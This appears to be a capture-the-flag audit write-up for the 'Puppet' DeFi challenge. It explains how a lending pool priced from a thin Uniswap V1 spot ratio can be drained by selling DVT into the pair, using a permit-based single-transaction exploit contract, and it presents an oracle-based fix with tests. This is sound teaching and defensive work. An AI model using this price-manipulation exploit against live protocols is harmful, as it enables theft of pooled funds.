# Puppet — Security Audit and Complete Solution

## Executive summary

Puppet lends DVT against ETH collateral calculated from the instantaneous DVT/ETH balance ratio of a Uniswap V1 pair. That on-chain value is a trading venue's spot price, not a safe lending oracle. With only 10 DVT and 10 ETH in the pair, an attacker holding 1,000 DVT can sell into it, substantially depress the quoted DVT price, and make the collateral requirement for the pool's 100,000 DVT inventory affordable.

The proof of concept performs the manipulation and borrowing atomically. The player must first make their DVT available to the attack contract, but a normal `approve` transaction would violate the challenge's one-transaction condition. Instead, the player signs an EIP-2612 permit off-chain; the constructor submits that signature, pulls the DVT, manipulates the market, and borrows to recovery in the player's single on-chain transaction. `permit` makes the atomic exploit possible, but it is not the vulnerability: the vulnerable decision is trusting a manipulable spot price for collateral.

## Assessment details

| Field | Value |
| --- | --- |
| Challenge | Puppet |
| Solidity | `0.8.25` |
| Framework | Foundry |
| Assets at risk | 100,000 DVT |
| Exploit transactions | 1 on-chain transaction; permit signature created off-chain |
| Overall severity | Critical |

## Scope

### Vulnerable implementation

- [`PuppetPool.sol`](../../src/puppet/PuppetPool.sol)
- [`Puppet.t.sol`](../../test/puppet/Puppet.t.sol) — complete one-transaction exploit

### Remediation

- [`PuppetPool.sol`](<../../src/puppet - fixed/PuppetPool.sol>) — trusted, freshness-checked price integration
- [`ITokenPriceOracle.sol`](<../../src/puppet - fixed/ITokenPriceOracle.sol>) — oracle boundary
- [`PuppetFixed.t.sol`](../../test/puppet/PuppetFixed.t.sol) — remediation regression suite

## Finding

### PP-01 — Lending collateral depends on a manipulable AMM spot price

**Severity:** Critical  
**Impact:** Complete loss of the pool's DVT liquidity

The vulnerable price calculation reads the pair's current ETH balance and current DVT reserve directly:

```solidity
return uniswapPair.balance * 1e18 / token.balanceOf(uniswapPair);
```

The collateral requirement is twice that value per borrowed token. A large DVT sale raises the pair's DVT reserve and drains ETH, so both terms move in the direction that makes DVT appear far cheaper. Because the borrower can trade immediately before calling `borrow`, the pool observes the attacker's manufactured price rather than a reliable valuation.

## Complete exploit

The player signs this approval message off-chain; signing does not increment the EOA nonce or create a transaction:

```solidity
token.permit(player, address(this), playerTokenBalance, deadline, v, r, s);
token.transferFrom(player, address(this), playerTokenBalance);
```

The attack constructor then sells the pulled DVT to Uniswap, queries the now-cheap collateral requirement, and borrows all pool DVT to recovery:

```solidity
token.approve(address(exchange), tokenAmount);
exchange.tokenToEthSwapInput(tokenAmount, 1, deadline);

uint256 amount = token.balanceOf(address(lendingPool));
lendingPool.borrow{value: lendingPool.calculateDepositRequired(amount)}(amount, recovery);
```

All state-changing operations occur during deployment of `PuppetAttacker`, so the player sends exactly one transaction. The full proof of concept—including EIP-712 digest construction and signature—is in [`Puppet.t.sol`](../../test/puppet/Puppet.t.sol).

## Attack state transition

| Stage | Uniswap DVT reserve | Uniswap ETH reserve | Pool collateral requirement for 100,000 DVT |
| --- | ---: | ---: | ---: |
| Initial state | 10 DVT | 10 ETH | 200,000 ETH |
| After attacker sells 1,000 DVT | Increases sharply | Decreases sharply | Falls to an affordable amount |
| After borrow | Manipulated | Manipulated | Pool has 0 DVT |

## Remediation design

The hardened pool no longer knows about, or reads from, a Uniswap pair. It accepts an `ITokenPriceOracle` at deployment and uses its independently derived 18-decimal DVT/ETH price. A production implementation should back this interface with a manipulation-resistant source—such as a sufficiently long TWAP with liquidity and observation checks, or an independent oracle—and carefully govern the oracle address.

The pool also rejects zero, future-dated, and stale answers. Failing closed on an unavailable oracle is preferable to accepting an untrustworthy valuation that can undercollateralize loans:

```solidity
(uint256 price, uint256 updatedAt) = priceOracle.getPrice(address(token));
if (price == 0) revert InvalidOraclePrice();
if (updatedAt > block.timestamp || block.timestamp - updatedAt > maxPriceAge) {
    revert StaleOraclePrice();
}
```

This design intentionally does not attempt to prohibit `permit`, swaps, or single-transaction compositions. Those are legitimate protocol features. The lending decision is secured by ensuring that an immediately manipulated venue cannot set the collateral value.

## Verification

Run the original exploit:

```bash
forge test --match-path 'test/puppet/Puppet.t.sol' -vv
```

Run the hardened regression suite:

```bash
forge test --match-path 'test/puppet/PuppetFixed.t.sol' -vv
```

The fixed suite deploys the same thin Uniswap V1 market as the challenge, executes the 1,000 DVT sale, and evaluates the original reserve-ratio formula directly. It verifies that this real spot-price manipulation cannot lower the hardened pool's collateral requirement; it also covers normal borrowing and zero or stale oracle answers.

## Conclusion

AMM reserves are executable market state, not a standalone lending oracle. The correct security boundary is a validated price source whose design resists the manipulation window relevant to the protocol's collateral and liquidation model. EIP-2612 permit merely removes an approval-transaction hurdle from the exploit; fixing or disabling it would leave the core oracle flaw intact.

[← Back to the challenge index](../../README.md)
